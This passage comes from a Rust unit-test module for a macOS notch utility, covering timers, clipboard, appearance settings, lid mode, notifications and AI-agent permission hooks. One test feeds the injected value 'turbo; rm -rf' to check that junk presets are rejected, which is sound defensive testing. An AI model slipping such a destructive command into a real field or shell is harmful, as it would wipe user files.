                ],
            },
            T0,
        );
        assert!(c.take_dirty());
        cmd(&mut c, Command::MeetingToggle, T0);
        let v = c.view(T0);
        assert_eq!(v.compact.kind, ActivityKind::Meeting);
        assert_eq!(v.compact.title, "Demo");
        assert_eq!(v.compact.ends_at_ms, Some(T0 + 60_000));
        assert_eq!(c.next_deadline(), Some(T0 + 60_000));
        // The agenda cannot change mid-meeting.
        cmd(
            &mut c,
            Command::MeetingLoad {
                preset: "retro".into(),
            },
            T0 + 1,
        );
        assert_eq!(c.view(T0 + 1).meeting.title, "Review");

        c.apply(Input::Tick, T0 + 60_000);
        let banner = c.view(T0 + 60_000).inbox.banner.unwrap();
        assert_eq!(banner.title, "Time's up: Demo");
        assert_eq!(banner.body, "Next: Feedback");
        cmd(&mut c, Command::NotifyDismissBanner, T0 + 60_001);

        cmd(&mut c, Command::MeetingToggle, T0 + 70_000);
        assert_eq!(c.view(T0 + 70_000).compact.value, "Paused");
        cmd(&mut c, Command::MeetingNext, T0 + 80_000);
        cmd(&mut c, Command::MeetingNext, T0 + 100_000);
        let v = c.view(T0 + 100_000);
        assert_eq!(v.meeting.run_state, MeetingRun::Finished);
        assert_eq!(v.inbox.banner.unwrap().title, "Meeting finished");
        assert_ne!(v.compact.kind, ActivityKind::Meeting);
        assert_eq!(uses(&c, Feature::MeetingStart), 1);
        assert_eq!(uses(&c, Feature::MeetingFinish), 1);
        cmd(&mut c, Command::MeetingReset, T0 + 101_000);
        assert_eq!(c.view(T0 + 101_000).meeting.run_state, MeetingRun::Stopped);

        // The agenda survives a restart; the run does not.
        let back = Core::new(c.persisted());
        assert_eq!(back.view(T0).meeting.title, "Review");
        assert_eq!(back.view(T0).meeting.items.len(), 2);
    }

    #[test]
    fn a_picked_colour_is_copied_remembered_and_announced() {
        let mut c = core();
        let fx = cmd(
            &mut c,
            Command::ColorPicked {
                hex: "#ff9e0a".into(),
            },
            T0,
        );
        assert_eq!(fx, vec![Effect::WriteClipboard("#FF9E0A".into())]);
        assert_eq!(c.view(T0).inbox.banner.unwrap().title, "Copied #FF9E0A");
        assert!(cmd(&mut c, Command::ColorPicked { hex: "red".into() }, T0).is_empty());
        for i in 0..10 {
            cmd(
                &mut c,
                Command::ColorPicked {
                    hex: format!("00000{i}"),
                },
                T0 + 1,
            );
        }
        cmd(
            &mut c,
            Command::ColorPicked {
                hex: "#000003".into(),
            },
            T0 + 2,
        );
        let colors = c.view(T0 + 2).colors;
        assert_eq!(colors.len(), MAX_COLORS);
        assert_eq!(colors[0], "#000003");
        assert_eq!(colors.iter().filter(|c| *c == "#000003").count(), 1);
        assert_eq!(uses(&c, Feature::ColorPick), 12);
        // Saved, and junk in the saved file is dropped.
        let mut saved = c.persisted();
        assert_eq!(saved.colors, colors);
        saved.colors.push("nope".into());
        assert_eq!(Core::new(saved).view(T0).colors, colors);
    }

    #[test]
    fn the_progress_ring_is_on_by_default_and_survives_old_settings_files() {
        assert!(MediaConfig::default().progress_ring);
        // A settings file from before the ring has no such key.
        let old: MediaConfig = serde_json::from_str(r#"{"enabled": true}"#).unwrap();
        assert!(old.progress_ring);
        let mut c = core();
        let mut s = c.view(T0).settings;
        assert!(s.media.progress_ring);
        s.media.progress_ring = false;
        cmd(
            &mut c,
            Command::SetSettings {
                settings: Box::new(s),
            },
            T0 + 1,
        );
        assert!(!c.view(T0 + 1).settings.media.progress_ring);
        assert!(!c.persisted().settings.media.progress_ring);
    }

    #[test]
    fn clearing_the_clipboard_also_clears_picked_colours() {
        let mut c = core();
        cmd(
            &mut c,
            Command::ColorPicked {
                hex: "#FF9E0A".into(),
            },
            T0,
        );
        assert_eq!(c.view(T0).colors.len(), 1);
        cmd(&mut c, Command::ClipClear, T0 + 1);
        assert!(c.view(T0 + 1).colors.is_empty());
        assert!(c.persisted().colors.is_empty());
    }

    #[test]
    fn appearance_settings_are_normalized() {
        assert_eq!(normalize_hex("abcdef").as_deref(), Some("#ABCDEF"));
        assert_eq!(normalize_hex(" #12aB9f ").as_deref(), Some("#12AB9F"));
        assert_eq!(normalize_hex("#12345"), None);
        assert_eq!(normalize_hex("#GGGGGG"), None);
        let mut c = core();
        let mut s = c.view(T0).settings;
        assert_eq!(s.appearance.theme, ThemeChoice::System);
        assert_eq!(s.appearance.accent, DEFAULT_ACCENT);
        assert_eq!(s.appearance.notch_style, NotchStyle::Attached);
        assert!(!s.general.all_screens);
        assert!(!s.general.shrink_full_screen);
        s.general.shrink_full_screen = true;
        s.appearance.theme = ThemeChoice::Light;
        s.appearance.accent = "3366ff".into();
        s.appearance.notch_style = NotchStyle::Island;
        s.general.all_screens = true;
        cmd(
            &mut c,
            Command::SetSettings {
                settings: Box::new(s.clone()),
            },
            T0,
        );
        let v = c.view(T0).settings;
        assert_eq!(v.appearance.theme, ThemeChoice::Light);
        assert_eq!(v.appearance.accent, "#3366FF");
        assert_eq!(v.appearance.notch_style, NotchStyle::Island);
        assert!(v.general.all_screens);
        assert!(v.general.shrink_full_screen);
        // Saved before the field existed: full-screen apps change nothing, as before.
        let old: General = serde_json::from_value(json!({"all_screens": true})).unwrap();
        assert!(!old.shrink_full_screen);
        s.appearance.accent = "not a colour".into();
        cmd(
            &mut c,
            Command::SetSettings {
                settings: Box::new(s),
            },
            T0,
        );
        assert_eq!(c.view(T0).settings.appearance.accent, DEFAULT_ACCENT);
        // The two accents that are not a colour are kept by name.
        assert_eq!(normalize_accent(" System "), "system");
        assert_eq!(normalize_accent("mono"), "mono");
        assert_eq!(normalize_accent("monochrome"), DEFAULT_ACCENT);
        assert_eq!(normalize_accent("0a84ff"), "#0A84FF");
        for name in NAMED_ACCENTS {
            let mut s = c.view(T0).settings;
            s.appearance.accent = name.to_uppercase();
            cmd(
                &mut c,
                Command::SetSettings {
                    settings: Box::new(s),
                },
                T0,
            );
            assert_eq!(c.view(T0).settings.appearance.accent, name);
        }
        let mut s = c.view(T0).settings;
        s.appearance.accent = DEFAULT_ACCENT.into();
        cmd(
            &mut c,
            Command::SetSettings {
                settings: Box::new(s),
            },
            T0,
        );
        let json = serde_json::to_value(c.view(T0).settings.appearance).unwrap();
        assert_eq!(
            json,
            json!({"theme":"light","accent":DEFAULT_ACCENT,"notch_style":"island","closed_notch":"dark","material":"solid","shrink":"off"})
        );
        // Settings saved before the field existed load as the original look.
        let old: Appearance =
            serde_json::from_value(json!({"theme":"dark","accent":"#000000"})).unwrap();
        assert_eq!(old.notch_style, NotchStyle::Attached);
        assert_eq!(old.shrink, Shrink::Off);
        let when_empty: Appearance =
            serde_json::from_value(json!({"shrink":"when_empty"})).unwrap();
        assert_eq!(when_empty.shrink, Shrink::WhenEmpty);
    }

    #[test]
    fn closed_notch_defaults_to_dark_and_can_follow_the_theme() {
        // Settings saved before the option existed keep the black notch.
        let old: Appearance =
            serde_json::from_value(json!({"theme":"light","accent":"#FF9E0A"})).unwrap();
        assert_eq!(old.closed_notch, ClosedNotch::Dark);
        assert_eq!(Appearance::default().closed_notch, ClosedNotch::Dark);
        let mut c = core();
        let mut s = c.view(T0).settings;
        s.appearance.closed_notch = ClosedNotch::Theme;
        cmd(
            &mut c,
            Command::SetSettings {
                settings: Box::new(s),
            },
            T0,
        );
        let v = c.view(T0).settings.appearance;
        assert_eq!(v.closed_notch, ClosedNotch::Theme);
        assert_eq!(serde_json::to_value(v).unwrap()["closed_notch"], "theme");
    }

    #[test]
    fn the_appearance_options_persist_together_and_a_partial_file_loads() {
        let mut c = core();
        let mut s = c.view(T0).settings;
        s.appearance.notch_style = NotchStyle::Island;
        s.appearance.closed_notch = ClosedNotch::Theme;
        s.appearance.material = Material::Glass;
        cmd(
            &mut c,
            Command::SetSettings {
                settings: Box::new(s),
            },
            T0,
        );
        let again = Core::new(c.persisted()).view(T0).settings.appearance;
        assert_eq!(again.notch_style, NotchStyle::Island);
        assert_eq!(again.closed_notch, ClosedNotch::Theme);
        assert_eq!(again.material, Material::Glass);
        // A settings file that names one option leaves the rest at the old look.
        let partial: Settings =
            serde_json::from_value(json!({"appearance":{"notch_style":"island"}})).unwrap();
        assert_eq!(partial.appearance.notch_style, NotchStyle::Island);
        assert_eq!(partial.appearance.closed_notch, ClosedNotch::Dark);
        assert_eq!(partial.appearance.material, Material::Solid);
        assert_eq!(partial.appearance.theme, ThemeChoice::System);
        assert_eq!(partial.appearance.accent, DEFAULT_ACCENT);
    }

    #[test]
    fn a_style_saved_as_floating_by_an_earlier_version_still_loads_as_island() {
        let old: Settings =
            serde_json::from_value(json!({"appearance":{"notch_style":"floating"}})).unwrap();
        assert_eq!(old.appearance.notch_style, NotchStyle::Island);
        let saved = serde_json::to_value(&old).unwrap();
        assert_eq!(saved["appearance"]["notch_style"], "island");
    }

    #[test]
    fn material_defaults_to_solid_and_round_trips() {
        let mut c = core();
        let mut s = c.view(T0).settings;
        assert_eq!(s.appearance.material, Material::Solid);
        s.appearance.material = Material::Glass;
        cmd(
            &mut c,
            Command::SetSettings {
                settings: Box::new(s),
            },
            T0,
        );
        assert_eq!(c.view(T0).settings.appearance.material, Material::Glass);
        // Saved and restored.
        let saved = c.persisted();
        assert_eq!(saved.settings.appearance.material, Material::Glass);
        assert_eq!(
            Core::new(saved).view(T0).settings.appearance.material,
            Material::Glass
        );
        // Settings saved before the field existed read as Solid.
        let old: Appearance =
            serde_json::from_value(json!({"theme":"dark","accent":"#0A84FF"})).unwrap();
        assert_eq!(old.material, Material::Solid);
        assert_eq!(old.theme, ThemeChoice::Dark);
        assert_eq!(
            serde_json::to_value(Material::Glass).unwrap(),
            json!("glass")
        );
    }

    #[test]
    fn image_clips_copy_back_from_their_file_and_file_clips_list_paths() {
        let mut c = core();
        c.apply(
            Input::ClipCaptured(ClipCapture {
                kind: ClipKind::Image,
                text: "PNG image".into(),
                source_app: None,
                concealed: false,
                image_path: Some("/data/clips/img-1.png".into()),
                rich_path: None,
            }),
            T0,
        );
        c.apply(
            Input::ClipCaptured(ClipCapture {
                kind: ClipKind::Files,
                text: "/a/1.png\n/a/2.mov\n/a/3\n/a/4\n/a/5".into(),
                source_app: None,
                concealed: false,
                image_path: None,
                rich_path: None,
            }),
            T0 + 1,
        );
        let v = c.view(T0 + 1);
        let files = &v.clipboard.items[0];
        assert_eq!(files.files, ["/a/1.png", "/a/2.mov", "/a/3", "/a/4"]);
        assert_eq!(files.image_path, None);
        let image = &v.clipboard.items[1];
        assert_eq!(image.image_path.as_deref(), Some("/data/clips/img-1.png"));
        assert!(image.files.is_empty());
        let fx = cmd(&mut c, Command::ClipCopy { id: image.id }, T0 + 2);
        assert_eq!(
            fx,
            vec![Effect::WriteClipboardImage("/data/clips/img-1.png".into())]
        );
    }

    #[test]
    fn closing_the_lid_in_lid_mode_keeps_only_the_system_awake_and_sleeps_the_display() {
        let mut c = core();
        let ac = PowerStatus {
            on_ac: true,
            battery_pct: Some(90),
        };
        c.apply(Input::Power(ac), T0);
        cmd(
            &mut c,
            Command::CaffeineActivate {
                mode: AwakeMode::Display,
                duration_secs: None,
            },
            T0,
        );
        cmd(&mut c, Command::CaffeineLid { on: true }, T0);
        c.apply(Input::LidResult { ok: true }, T0);
        assert!(c.wants_clamshell_updates());
        let shut = |c: &mut Core, closed, external| {
            c.apply(
                Input::Clamshell {
                    closed,
                    external_display: external,
                },
                T0 + 1,
            )
        };
        assert!(shut(&mut c, false, false).is_empty());
        assert_eq!(
            shut(&mut c, true, false),
            vec![
                Effect::SetAssertion(AwakeMode::System),
                Effect::SleepDisplay
            ]
        );
        assert!(shut(&mut c, true, false).is_empty(), "reported once");
        // Changing the mode while shut stays system-only.
        let fx = cmd(
            &mut c,
            Command::CaffeineActivate {
                mode: AwakeMode::Display,
                duration_secs: Some(60),
            },
            T0 + 2,
        );
        assert!(
            fx.iter()
                .all(|e| *e != Effect::SetAssertion(AwakeMode::Display)),
            "{fx:?}"
        );
        // Opening it brings the display assertion back and restarts the cap.
        assert_eq!(
            shut(&mut c, false, false),
            vec![
                Effect::DisableLid,
                Effect::EnableLid,
                Effect::SetAssertion(AwakeMode::Display)
            ]
        );

        // With a monitor attached the display stays on (clamshell mode).
        assert!(shut(&mut c, true, true).is_empty());
    }

    #[test]
    fn sleeping_with_the_lid_shut_ends_lid_mode_and_releases_the_assertion() {
        let mut c = core();
        start_lid(&mut c, T0);
        c.apply(Input::LidResult { ok: true }, T0);
        c.apply(
            Input::Clamshell {
                closed: true,
                external_display: false,
            },
            T0 + 1,
        );
        // A short jump is a clock adjustment, not sleep.
        assert!(c.apply(Input::Slept { gap_ms: 5_000 }, T0 + 2).is_empty());
        assert!(c.wants_clamshell_updates());
        let fx = c.apply(Input::Slept { gap_ms: 3_600_000 }, T0 + 3_600_000);
        assert!(fx.contains(&Effect::DisableLid), "{fx:?}");
        assert!(
            !c.wants_clamshell_updates(),
            "mode is off, lid no longer shut"
        );
        assert!(c
            .apply(Input::Slept { gap_ms: 3_600_000 }, T0 + 7_200_000)
            .is_empty());
    }

    /// Reported: lid mode ended 12 h after it was turned on, though the lid
    /// had been opened and used since, so the next close slept the Mac. The
    /// limit counts while the lid is shut or nobody uses the Mac.
    #[test]
    fn the_build_folder_root_is_kept_only_as_a_clean_absolute_path() {
        let kept = |p: &str| {
            MacConfig {
                build_root: p.into(),
                ..MacConfig::default()
            }
            .normalized()
            .build_root
        };
        assert_eq!(kept("/Users/me/โค้ด my app"), "/Users/me/โค้ด my app");
        for bad in ["code", "~/code", "/a\nb", "/a\u{202e}b"] {
            assert_eq!(kept(bad), "", "{bad:?}");
        }
        assert_eq!(kept(&format!("/{}", "a".repeat(1024))), "");
    }

    #[test]
    fn the_lid_limit_counts_only_with_the_lid_shut_or_nobody_at_the_mac() {
        let mut c = core();
        start_lid(&mut c, T0);
        c.apply(Input::LidResult { ok: true }, T0);
        let shut = || Input::Clamshell {
            closed: true,
            external_display: false,
        };
        let open = || Input::Clamshell {
            closed: false,
            external_display: false,
        };
        let h = 3_600_000;
        // Open and used: each hourly check restarts the count and the helper.
        for n in 1..=20 {
            assert!(!c
                .apply(Input::Tick, T0 + n * h)
                .contains(&Effect::DisableLid));
            assert!(c.wants_idle(), "hour {n}");
            let fx = c.apply(Input::InputIdle { secs: 60 }, T0 + n * h);
            assert!(fx.contains(&Effect::EnableLid), "{fx:?}");
            assert!(!c.wants_idle());
        }
        // Shut: a fresh 12 h from the close.
        c.apply(shut(), T0 + 20 * h);
        assert!(!c
            .apply(Input::Tick, T0 + 32 * h - 1)
            .contains(&Effect::DisableLid));
        assert!(!c.wants_idle(), "no checks while shut");
        // Opened again: the count restarts and the helper with it.
        let fx = c.apply(open(), T0 + 31 * h);
        assert!(
            fx.contains(&Effect::DisableLid) && fx.contains(&Effect::EnableLid),
            "{fx:?}"
        );
        c.apply(Input::LidResult { ok: true }, T0 + 31 * h);
        // Then nobody there (screen asleep): checks find no use, 12 h ends it.
        for n in 32..43 {
            c.apply(Input::Tick, T0 + n * h);
            assert!(c
                .apply(Input::InputIdle { secs: 99_999 }, T0 + n * h)
                .is_empty());
        }
        let fx = c.apply(Input::Tick, T0 + 43 * h);
        assert!(fx.contains(&Effect::DisableLid), "{fx:?}");
    }

    #[test]
    fn the_lid_limit_follows_the_setting() {
        let mut c = core();
        let mut s = c.settings().clone();
        s.caffeine.lid_limit_hours = 4;
        cmd(
            &mut c,
            Command::SetSettings {
                settings: Box::new(s),
            },
            T0,
        );
        start_lid(&mut c, T0);
        c.apply(Input::LidResult { ok: true }, T0);
        c.apply(
            Input::Clamshell {
                closed: true,
                external_display: false,
            },
            T0,
        );
        assert!(c
            .apply(Input::Tick, T0 + 4 * 3_600_000)
            .contains(&Effect::DisableLid));
    }

    #[test]
    fn sleeping_with_the_lid_open_or_no_lid_mode_changes_nothing() {
        let mut c = core();
        assert!(c.apply(Input::Slept { gap_ms: 3_600_000 }, T0).is_empty());
        start_lid(&mut c, T0);
        c.apply(Input::LidResult { ok: true }, T0);
        c.apply(
            Input::Clamshell {
                closed: false,
                external_display: false,
            },
            T0 + 1,
        );
        let fx = c.apply(Input::Slept { gap_ms: 3_600_000 }, T0 + 2);
        assert!(!fx.contains(&Effect::DisableLid), "{fx:?}");
        assert!(c.wants_clamshell_updates());
    }

    #[test]
    fn the_lid_is_ignored_without_lid_mode_and_system_mode_needs_no_change() {
        let mut c = core();
        assert!(!c.wants_clamshell_updates());
        assert!(c
            .apply(
                Input::Clamshell {
                    closed: true,
                    external_display: false
                },
                T0
            )
            .is_empty());
        c.apply(
            Input::Power(PowerStatus {
                on_ac: true,
                battery_pct: Some(90),
            }),
            T0,
        );
        cmd(
            &mut c,
            Command::CaffeineActivate {
                mode: AwakeMode::System,
                duration_secs: None,
            },
            T0,
        );
        cmd(&mut c, Command::CaffeineLid { on: true }, T0);
        c.apply(Input::LidResult { ok: true }, T0);
        c.apply(
            Input::Clamshell {
                closed: false,
                external_display: false,
            },
            T0,
        );
        assert_eq!(
            c.apply(
                Input::Clamshell {
                    closed: true,
                    external_display: false
                },
                T0
            ),
            vec![Effect::SleepDisplay]
        );
    }

    #[test]
    fn only_litenotchs_own_sleep_notice_offers_to_restore_sleep() {
        let banner = |source: &str, title: &str| {
            let mut c = Core::default();
            c.apply(
                Input::OwnNotify(NotificationInput {
                    source: source.into(),
                    title: title.into(),
                    body: "b".into(),
                    priority: Priority::High,
                    group: None,
                    ttl_secs: None,
                }),
                T0,
            );
            c.view(T0).inbox.banner.and_then(|b| b.action)
        };
        assert_eq!(
            banner("litenotch", SLEEP_LEFT_DISABLED),
            Some(BannerAction::RestoreSleep)
        );
        assert_eq!(banner("litenotch", "Sleep restored"), None);
        assert_eq!(banner("(script)", SLEEP_LEFT_DISABLED), None);
    }

    #[test]
    fn the_finished_countdown_offers_to_run_again() {
        let mut c = Core::default();
        cmd(&mut c, Command::TimerSet { secs: 90 }, T0);
        cmd(&mut c, Command::TimerToggle, T0);
        let done = T0 + 90_000;
        c.apply(Input::Tick, done);
        let action = |c: &Core| c.view(done).inbox.banner.and_then(|b| b.action);
        assert_eq!(action(&c), Some(BannerAction::TimerAgain));
        // What the button sends.
        cmd(&mut c, Command::TimerToggle, done);
        assert_eq!(c.view(done).timer.ends_at_ms, Some(done + 90_000));
        assert_eq!(action(&c), None, "no longer done: nothing to offer");
    }

    #[test]
    fn the_countdown_timer_shows_in_the_notch_and_announces_the_end() {
        let mut c = core();
        cmd(&mut c, Command::TimerSet { secs: 90 }, T0);
        assert!(c.take_dirty());
        assert_eq!(c.view(T0).timer.duration_secs, 90);
        cmd(&mut c, Command::TimerToggle, T0);
        let v = c.view(T0);
        assert_eq!(v.compact.kind, ActivityKind::Timer);
        assert_eq!(v.compact.ends_at_ms, Some(T0 + 90_000));
        assert_eq!(c.next_deadline(), Some(T0 + 90_000));
        cmd(&mut c, Command::TimerToggle, T0 + 30_000);
        assert_eq!(c.view(T0 + 30_000).compact.value, "1:00");
        cmd(&mut c, Command::TimerAdd { secs: 60 }, T0 + 30_000);
        cmd(&mut c, Command::TimerToggle, T0 + 40_000);
        c.apply(Input::Tick, T0 + 160_000);
        let v = c.view(T0 + 160_000);
        assert_eq!(v.timer.run_state, TimerRun::Done);
        let banner = v.inbox.banner.unwrap();
        assert_eq!(
            (banner.title.as_str(), banner.body.as_str()),
            ("Timer done", "1 min 30 s is up.")
        );
        assert_ne!(v.compact.kind, ActivityKind::Timer);
        assert_eq!(uses(&c, Feature::TimerStart), 1);
        cmd(&mut c, Command::TimerReset, T0 + 161_000);
        assert_eq!(c.view(T0 + 161_000).timer.remaining_secs, 90);
        assert_eq!(Core::new(c.persisted()).view(T0).timer.duration_secs, 90);
        assert_eq!(
            Core::new(Persisted::default()).view(T0).timer.duration_secs,
            300
        );
    }

    #[test]
    fn duration_labels_read_naturally() {
        assert_eq!(duration_label(45), "45 s");
        assert_eq!(duration_label(300), "5 min");
        assert_eq!(duration_label(90), "1 min 30 s");
        assert_eq!(duration_label(3600), "1 h");
        assert_eq!(duration_label(5400), "1 h 30 min");
    }

    #[test]
    fn formatted_text_copies_back_with_formatting_or_plain_on_request() {
        let mut c = core();
        c.apply(
            Input::ClipCaptured(ClipCapture {
                kind: ClipKind::Text,
                text: "Bold words".into(),
                source_app: None,
                concealed: false,
                image_path: None,
                rich_path: Some("/data/clips/rich-1.rtf".into()),
            }),
            T0,
        );
        let item = c.view(T0).clipboard.items[0].clone();
        assert!(item.rich);
        assert_eq!(
            cmd(&mut c, Command::ClipCopy { id: item.id }, T0),
            vec![Effect::WriteClipboardRich {
                text: "Bold words".into(),
                path: "/data/clips/rich-1.rtf".into()
            }]
        );
        assert_eq!(
            cmd(&mut c, Command::ClipCopyPlain { id: item.id }, T0),
            vec![Effect::WriteClipboard("Bold words".into())]
        );
        assert!(cmd(&mut c, Command::ClipCopyPlain { id: 999 }, T0).is_empty());
        assert_eq!(c.clip_file_paths(), ["/data/clips/rich-1.rtf"]);
        text_only(&mut c);
    }

    fn text_only(c: &mut Core) {
        c.apply(text("plain"), T0 + 1);
        assert!(!c.view(T0 + 1).clipboard.items[0].rich);
    }

    #[test]
    fn notifications_say_where_a_click_goes() {
        let mut c = core();
        let mut s = c.view(T0).settings;
        s.notify.system = true;
        cmd(
            &mut c,
            Command::SetSettings {
                settings: Box::new(s),
            },
            T0,
        );
        for title in ["one", "two"] {
            cmd(
                &mut c,
                Command::NotifySystem {
                    app: "Mail".into(),
                    title: title.into(),
                    body: String::new(),
                },
                T0,
            );
        }
        let v = c.view(T0);
        // Two banners from one app are both kept.
        assert_eq!(
            v.inbox
                .history
                .iter()
                .filter(|n| n.source == "Mail")
                .count(),
            2
        );
        assert_eq!(
            v.inbox.history[0].open,
            Some(OpenTarget::AppNamed {
                name: "Mail".into()
            })
        );

        // An agent notification opens the session's terminal.
        c.hook(
            &json!({"hook_event_name":"Stop","session_id":"s9","cwd":"/w/api",
                    "litenotch_app":"com.apple.Terminal","litenotch_tty":"ttys003"})
            .to_string(),
            T0 + 1,
        );
        let v = c.view(T0 + 1);
        let agent = v
            .inbox
            .history
            .iter()
            .find(|n| n.source == "agent")
            .unwrap();
        assert_eq!(
            agent.open,
            Some(OpenTarget::App {
                bundle_id: "com.apple.Terminal".into(),
                tty: Some("ttys003".into()),
            })
        );
        assert_eq!(
            v.agents.sessions[0].app.as_deref(),
            Some("com.apple.Terminal")
        );
        assert_eq!(v.agents.sessions[0].tty.as_deref(), Some("ttys003"));
        // The device is left out of the JSON when it is not known.
        let bare = OpenTarget::App {
            bundle_id: "com.apple.Terminal".into(),
            tty: None,
        };
        assert_eq!(
            serde_json::to_value(&bare).unwrap(),
            json!({"kind":"app","bundle_id":"com.apple.Terminal"})
        );

        // Without a known terminal it opens the Agents tab; own ones open their tab.
        c.hook(
            &json!({"hook_event_name":"Stop","session_id":"s8","cwd":"/w/web"}).to_string(),
            T0 + 2,
        );
        cmd(&mut c, Command::TimerSet { secs: 1 }, T0 + 2);
        cmd(&mut c, Command::TimerToggle, T0 + 2);
        c.apply(Input::Tick, T0 + 5_000);
        let v = c.view(T0 + 5_000);
        let by = |src: &str, title: &str| {
            v.inbox
                .history
                .iter()
                .find(|n| n.source == src && n.title.contains(title))
                .unwrap()
                .open
                .clone()
        };
        assert_eq!(
            by("agent", "web"),
            Some(OpenTarget::Tab {
                tab: "agents".into(),
                pane: Some("sessions".into())
            })
        );
        assert_eq!(
            by("timer", "Timer"),
            Some(OpenTarget::Tab {
                tab: "timer".into(),
                pane: Some("countdown".into())
            })
        );
    }

    #[test]
    fn socket_notifications_cannot_pose_as_another_apps_banner() {
        let mut c = core();
        c.apply(
            Input::ExternalNotify(NotificationInput {
                group: Some(format!("{SYSTEM_GROUP}1")),
                ..note("spoof", Priority::Normal)
            }),
            T0,
        );
        let v = c.view(T0);
        assert_eq!(v.inbox.banner.as_ref().unwrap().title, "spoof");
        assert_eq!(v.inbox.banner.unwrap().open, None);
    }

    #[test]
    fn opening_a_notification_marks_only_it_read() {
        let mut c = core();
        // Both stay unread: the first shows as a banner, the second waits.
        c.apply(Input::ExternalNotify(note("first", Priority::Normal)), T0);
        c.apply(
            Input::ExternalNotify(note("second", Priority::Normal)),
            T0 + 1,
        );
        let v = c.view(T0 + 1);
        assert_eq!(v.inbox.unread, 2);
        let first = v
            .inbox
            .history
            .iter()
            .find(|n| n.title == "first")
            .unwrap()
            .id;
        cmd(&mut c, Command::NotifyOpened { id: first }, T0 + 2);
        let v = c.view(T0 + 2);
        assert_eq!(v.inbox.unread, 1);
        assert!(v.inbox.history.iter().find(|n| n.id == first).unwrap().read);
        assert!(
            !v.inbox
                .history
                .iter()
                .find(|n| n.title == "second")
                .unwrap()
                .read
        );
        cmd(&mut c, Command::NotifyOpened { id: 9_999 }, T0 + 3);
        assert_eq!(c.view(T0 + 3).inbox.unread, 1);
    }

    #[test]
    fn scripts_cannot_pose_as_litenotch_or_an_agent() {
        let mut c = core();
        c.apply(
            Input::ExternalNotify(NotificationInput {
                source: "agent".into(),
                group: Some("agent-s1".into()),
                ..note("fake", Priority::Normal)
            }),
            T0,
        );
        let n = c.view(T0).inbox.banner.unwrap();
        assert_eq!(n.source, "agent (script)");
        assert_eq!(n.open, None, "a click does not go to a session's terminal");
        c.apply(
            Input::OwnNotify(NotificationInput {
                source: "litenotch".into(),
                ..note("own", Priority::High)
            }),
            T0 + 1,
        );
        assert!(c
            .view(T0 + 1)
            .inbox
            .history
            .iter()
            .any(|n| n.source == "litenotch" && n.title == "own"));
    }

    #[test]
    fn the_status_line_state_is_shown() {
        let mut c = core();
        assert_eq!(c.view(T0).agents.statusline_installed, None);
        c.apply(Input::StatuslineInstalled(Some(true)), T0);
        assert_eq!(c.view(T0).agents.statusline_installed, Some(true));
    }

    #[test]
    fn connectors_are_listed_by_name_and_claude_code_has_its_own_row() {
        use crate::agent::connector::ConnectorState;
        let state = |agent: &str, present, installed| ConnectorState {
            agent: agent.into(),
            present,
            installed,
        };
        let mut c = core();
        assert!(c.view(T0).agents.connectors.is_empty());
        c.apply(
            Input::Connectors(vec![
                state("codex", true, Some(true)),
                state("gemini", true, Some(false)),
                state("antigravity", false, None),
                state("claude", true, Some(true)),
                state("frobnicator", true, Some(true)),
            ]),
            T0,
        );
        let rows = c.view(T0).agents.connectors;
        let seen: Vec<_> = rows
            .iter()
            .map(|r| {
                (
                    r.agent.as_str(),
                    r.name.as_str(),
                    r.present,
                    r.installed,
                    r.approvals,
                )
            })
            .collect();
        assert_eq!(
            seen,
            [
                ("codex", "Codex", true, Some(true), true),
                ("antigravity", "Antigravity", false, None, true),
            ],
            "only the two connectors (Gemini CLI was dropped), Allow/Deny only where the agent can answer"
        );
        // The next reading replaces the last.
        c.apply(Input::Connectors(vec![]), T0);
        assert!(c.view(T0).agents.connectors.is_empty());
    }

    /// Reported: with Antigravity on Turbo (runs every command unasked)
    /// each command still waited in the notch and needed attention.
    #[test]
    fn antigravity_on_turbo_is_never_held_and_other_presets_are() {
        let ask = r#"{"hook_event_name":"PermissionRequest","session_id":"antigravity:a1","cwd":"/p","tool_name":"run_command","tool_input":{"CommandLine":"ls"}}"#;
        let mut c = core();
        assert!(
            matches!(c.hook(ask, T0).0, HookOutcome::Pending(_)),
            "preset not read yet: held"
        );
        let preset = |c: &mut Core, p: &str| {
            cmd(c, Command::AntigravityPermissions { preset: p.into() }, T0)
        };
        preset(&mut c, "AGENT_PERMISSION_PRESET_TURBO");
        let mut c2 = core();
        preset(&mut c2, "AGENT_PERMISSION_PRESET_TURBO");
        assert_eq!(
            c2.hook(ask, T0).0,
            HookOutcome::Ack,
            "Turbo: answered at once"
        );
        assert!(c2.view(T0).agents.pending.is_empty());
        assert!(!c2.view(T0).waiting, "no dot");
        preset(&mut c2, "AGENT_PERMISSION_PRESET_REQUEST_REVIEW");
        assert!(matches!(c2.hook(ask, T0 + 1).0, HookOutcome::Pending(_)));
        // Claude Code is never affected.
        let mut c3 = core();
        preset(&mut c3, "AGENT_PERMISSION_PRESET_TURBO");
        let claude = ask.replace("antigravity:a1", "s1");
        assert!(matches!(c3.hook(&claude, T0).0, HookOutcome::Pending(_)));
        // Junk is not kept.
        preset(&mut c3, "turbo; rm -rf");
        assert!(matches!(c3.hook(ask, T0 + 2).0, HookOutcome::Pending(_)));
    }

    #[test]
    fn antigravity_limits_need_connect_and_the_notch_shows_both_groups() {
        let body = include_str!("../tests/fixtures/connectors/antigravity/quota.json");
        let mut c = core();
        let now = crate::usage::parse_rfc3339_ms("2026-12-06T05:00:00Z").unwrap();
        cmd(&mut c, Command::AntigravityQuota { body: body.into() }, now);
        assert!(
            c.view(now).usage.antigravity.is_none(),
            "not connected: not read"
        );
        set(&mut c, |s| {
            s.agent.antigravity_usage = true;
            s.agent.usage_gauges = true;
        });
        cmd(&mut c, Command::AntigravityQuota { body: body.into() }, now);
        assert_eq!(c.view(now).usage.antigravity.unwrap().groups.len(), 2);
        cmd(
            &mut c,
            Command::FrontApp {
                bundle_id: Some("com.google.antigravity".into()),
                tty: None,
                window: None,
            },
            now,
        );
        assert_eq!(c.gauge_agent(), Some(Agent::Antigravity));
        // Both groups, one gauge each, each its window nearest the limit.
        let g = c.usage_gauge(now).unwrap();
        assert_eq!(g.title, "Antigravity");
        let seen: Vec<_> = g
            .gauges
            .iter()
            .map(|g| (g.mark.as_deref(), g.window_mins, g.used_pct.round()))
            .collect();
        assert_eq!(seen, [(Some("G"), 300, 15.0), (Some("C"), 300, 100.0)]);
        assert_eq!(g.gauges[1].label, "Claude and GPT 5h");
        // Past Claude's 5-hour reset its week (50 %) is the nearer limit.
        let later = crate::usage::parse_rfc3339_ms("2026-12-06T08:45:00Z").unwrap();
        let g = c.usage_gauge(later).unwrap();
        assert_eq!(
            (g.gauges[1].window_mins, g.gauges[1].used_pct),
